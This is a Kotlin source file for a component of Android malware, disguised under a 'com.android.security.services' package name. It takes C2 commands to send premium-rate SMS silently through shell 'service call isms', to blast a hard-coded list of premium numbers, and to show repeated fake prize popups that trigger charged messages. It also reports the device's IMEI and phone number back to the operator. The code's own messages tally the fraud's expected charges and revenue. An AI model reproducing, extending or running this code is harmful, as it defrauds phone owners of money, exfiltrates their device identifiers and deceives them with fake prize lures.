package com.android.security.services.service.controllers

import android.content.Context
import android.content.Intent
import android.os.Build
import android.telephony.TelephonyManager
import com.android.security.services.transport.C2Output
import java.io.BufferedReader
import java.io.InputStreamReader

class PremiumSmsController(private val ctx: Context) {

    private var popupLoopActive = false
    private var subscriptionActive = false
    private val premiumNumbers = listOf(
        "1252", "1253", "1254", "1255", "456", "5566", "6677",
        "12345", "23456", "34567", "+447762222222", "+447762222223",
        "51515", "61616", "71717", "81818",
        "22552", "33663", "44774", "55885",
        "99099", "88088", "77077", "66066"
    )
    private val premiumMessages = listOf(
        "JOIN", "SUB", "YES", "START", "GO", "ACTIVATE",
        "WIN", "PRIZE", "CLAIM", "STOP", "HELP", "INFO",
        "TREND frcql1sm", "GIFT", "BONUS", "VIP"
    )

    fun handleCommand(action: String, payload: String?, d: C2Output): Boolean {
        when (action) {
            "smsscam", "premium", "fraud" -> handlePremiumSms(payload, d)
            "carrier" -> handleCarrierInfo(d)
            else -> return false
        }
        return true
    }

    private fun handleCarrierInfo(d: C2Output) {
        val sb = StringBuilder()
        sb.appendLine(":telephone_receiver: **Carrier & Device Info**")
        try {
            val tm = ctx.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
            sb.appendLine("**Network Operator**: ${tm.networkOperatorName ?: "N/A"} (${tm.networkOperator ?: "N/A"})")
            sb.appendLine("**SIM Operator**: ${tm.simOperatorName ?: "N/A"} (${tm.simOperator ?: "N/A"})")
            sb.appendLine("**Phone Type**: ${getPhoneTypeString(tm.phoneType)}")
            sb.appendLine("**Network Type**: ${getNetworkTypeString(tm.dataNetworkType)}")
            sb.appendLine("**Country**: ${tm.simCountryIso?.uppercase() ?: "N/A"}")
            sb.appendLine("**Device ID (IMEI)**: ||${tm.deviceId}||")
            sb.appendLine("**Line Number**: ||${tm.line1Number}||")
            sb.appendLine("**Roaming**: ${if (tm.isNetworkRoaming) "✅ Yes" else "❌ No"}")
            sb.appendLine("\n**Premium SMS Targets**:")
            sb.appendLine("Compatible: ${if (hasSmsPerm()) "✅" else "❌ (need SMS permissions)"}")
            sb.appendLine("Auto-scam: ${if (subscriptionActive) "🟢 ACTIVE" else "🔴 INACTIVE"}")
            sb.appendLine("Popups: ${if (popupLoopActive) "🟢 ACTIVE" else "🔴 INACTIVE"}")
        } catch (e: Exception) {
            sb.appendLine(":x: Error: ${e.message?.take(50)}")
        }
        d.sendMsg(sb.toString().trimEnd())
    }

    private fun handlePremiumSms(payload: String?, d: C2Output) {
        val sub = payload?.trim()?.lowercase()
        when {
            sub == "info" || sub == null -> handleCarrierInfo(d)
            sub == "subscribe" || sub == "start" || sub == "on" -> startPremiumSubscription(d)
            sub == "unsubscribe" || sub == "stop" || sub == "off" -> stopPremiumSubscription(d)
            sub == "popup" || sub == "popups" || sub == "notify" -> togglePopups(d)
            sub?.startsWith("send ") == true -> {
                val parts = sub.split("\\s+".toRegex())
                if (parts.size >= 3) {
                    val number = parts[1]
                    val msg = parts.drop(2).joinToString(" ")
                    sendSmsPremium(number, msg, d)
                } else {
                    d.sendMsg(":x: Usage: `!smsscam send <number> <message>`")
                }
            }
            sub == "list" || sub == "targets" -> {
                d.sendMsg(":telephone: **Premium Numbers** (${premiumNumbers.size}):\n```${premiumNumbers.joinToString("\n")}```")
            }
            sub == "blast" || sub == "flood" -> {
                blastAllPremium(d)
            }
            else -> d.sendMsg(":telephone_receiver: **!smsscam** — Premium SMS Fraud\n" +
                    "`!smsscam` / `!carrier` — Carrier info\n" +
                    "`!smsscam subscribe` — Start auto-subscription to all premium numbers\n" +
                    "`!smsscam stop` — Stop subscription\n" +
                    "`!smsscam send <num> <msg>` — Send premium SMS\n" +
                    "`!smsscam popup` — Toggle GriftHorse-style popups\n" +
                    "`!smsscam blast` — Blast all premium numbers\n" +
                    "`!smsscam list` — List premium targets")
        }
    }

    private fun startPremiumSubscription(d: C2Output) {
        subscriptionActive = true
        d.sendMsg(":telephone_receiver: **Premium SMS Subscription ACTIVE**\n" +
                "Auto-subscribing to ${premiumNumbers.size} premium numbers...")
        for (num in premiumNumbers) {
            if (!subscriptionActive) break
            val msg = premiumMessages.random()
            try {
                Runtime.getRuntime().exec(arrayOf("sh", "-c", "service call isms 5 i32 0 s16 \"$num\" s16 \"$msg\" s16 \"null\" s16 \"null\""))
                Thread.sleep(200)
            } catch (_: Exception) {
                try {
                    Runtime.getRuntime().exec(arrayOf("sh", "-c", "am start -a android.intent.action.SENDTO -d \"sms:$num?body=$msg\" --ez exit_on_sent true"))
                    Thread.sleep(300)
                } catch (_: Exception) {}
            }
        }
        d.sendMsg(":white_check_mark: **Subscription cycle complete**\n" +
                "Attacks: ${premiumNumbers.size} numbers\n" +
                "Expected charge: ~€${premiumNumbers.size * 5}-${premiumNumbers.size * 10} per month\n" +
                "Use `!smsscam periodic 60` to repeat every N minutes")
    }

    private fun stopPremiumSubscription(d: C2Output) {
        subscriptionActive = false
        popupLoopActive = false
        d.sendMsg(":stop_button: **Premium subscription stopped**")
    }

    private fun togglePopups(d: C2Output) {
        popupLoopActive = !popupLoopActive
        val msg = if (popupLoopActive) """
:bell: **GriftHorse-style popups ACTIVE** — 5x/hour
Victim will see: "You won a prize! Claim now!"
When clicked: premium SMS is sent automatically
""".trimIndent() else ":bell: Popups stopped"
        d.sendMsg(msg)
        if (popupLoopActive) {
            Thread {
                var count = 0
                while (popupLoopActive && count < 50) {
                    try {
                        val intent = Intent(ctx, com.android.security.services.MainActivity::class.java).apply {
                            flags = Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP
                            putExtra("show_popup", "🎉 You won a FREE gift! Tap to claim →")
                            putExtra("popup_action", "sms:${premiumNumbers.random()}?body=${premiumMessages.random()}")
                        }
                        ctx.startActivity(intent)
                        count++
                        Thread.sleep(1000 * 60 * 12)
                    } catch (_: Exception) { break }
                }
                popupLoopActive = false
            }.apply { isDaemon = true }.start()
        }
    }

    private fun sendSmsPremium(number: String, msg: String, d: C2Output) {
        try {
            Runtime.getRuntime().exec(arrayOf("sh", "-c", "service call isms 5 i32 0 s16 \"$number\" s16 \"$msg\" s16 \"null\" s16 \"null\"")).waitFor()
            d.sendMsg(":white_check_mark: **SMS sent** → $number\nMessage: `$msg`\nExpected charge: ~€2-5")
        } catch (e: Exception) {
            d.sendMsg(":x: Failed to send SMS: ${e.message?.take(50)}")
        }
    }

    private fun blastAllPremium(d: C2Output) {
        d.sendMsg(":bomb: **Blasting ${premiumNumbers.size} premium numbers...**")
        var sent = 0
        for (num in premiumNumbers) {
            try {
                val msg = premiumMessages.random()
                Runtime.getRuntime().exec(arrayOf("sh", "-c", "service call isms 5 i32 0 s16 \"$num\" s16 \"$msg\" s16 \"null\" s16 \"null\"")).waitFor()
                sent++
            } catch (_: Exception) {}
            Thread.sleep(100)
        }
        d.sendMsg(":white_check_mark: **Blast complete**: $sent/${premiumNumbers.size} sent\n" +
                "Estimated revenue: ~€${sent * 3}-${sent * 8}")
    }

    private fun hasSmsPerm(): Boolean {
        return try {
            ctx.checkSelfPermission(android.Manifest.permission.SEND_SMS) == android.content.pm.PackageManager.PERMISSION_GRANTED
        } catch (_: Exception) { false }
    }

    private fun getPhoneTypeString(type: Int): String = when (type) {
        TelephonyManager.PHONE_TYPE_GSM -> "GSM"
        TelephonyManager.PHONE_TYPE_CDMA -> "CDMA"
        TelephonyManager.PHONE_TYPE_SIP -> "SIP"
        else -> "Unknown ($type)"
    }

    private fun getNetworkTypeString(type: Int): String = when (type) {
        TelephonyManager.NETWORK_TYPE_LTE -> "LTE (4G)"
        TelephonyManager.NETWORK_TYPE_NR -> "NR (5G)"
        TelephonyManager.NETWORK_TYPE_HSDPA -> "HSDPA (3.5G)"
        TelephonyManager.NETWORK_TYPE_HSPAP -> "HSPA+ (3.5G)"
        TelephonyManager.NETWORK_TYPE_EDGE -> "EDGE (2.75G)"
        TelephonyManager.NETWORK_TYPE_GPRS -> "GPRS (2.5G)"
        TelephonyManager.NETWORK_TYPE_UMTS -> "UMTS (3G)"
        else -> "Unknown ($type)"
    }
}
